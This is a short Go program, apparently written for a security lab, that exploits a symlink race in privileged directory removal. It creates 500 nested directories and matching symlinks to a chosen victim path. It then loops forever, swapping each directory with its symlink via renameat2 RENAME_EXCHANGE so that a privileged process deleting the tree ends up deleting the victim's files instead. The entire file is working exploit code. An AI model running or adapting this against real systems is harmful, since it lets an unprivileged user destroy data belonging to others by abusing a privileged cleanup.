// Race courses an account that does not want a directory of its own removed
// safely: it makes directories in TREE, and keeps exchanging each one with a
// link to VICTIM, so that whoever removes TREE may remove what VICTIM has. It
// runs on a target of the lab.
package main

import (
	"fmt"
	"os"
	"path/filepath"
	"strconv"

	"golang.org/x/sys/unix"
)

func main() {
	if err := race(os.Args[1], os.Args[2], os.Args[3]); err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
}

func race(tree, links, victim string) error {
	const n = 500
	for i := range n {
		name := strconv.Itoa(i)
		if err := os.MkdirAll(filepath.Join(tree, name, "a", "b"), 0o755); err != nil {
			return err
		}
		if err := os.Symlink(victim, filepath.Join(links, name)); err != nil {
			return err
		}
	}
	fmt.Println("ready")
	for {
		for i := range n {
			name := strconv.Itoa(i)
			// fails once the directory is gone, or no longer ours
			_ = unix.Renameat2(unix.AT_FDCWD, filepath.Join(tree, name), unix.AT_FDCWD, filepath.Join(links, name), unix.RENAME_EXCHANGE)
		}
	}
}
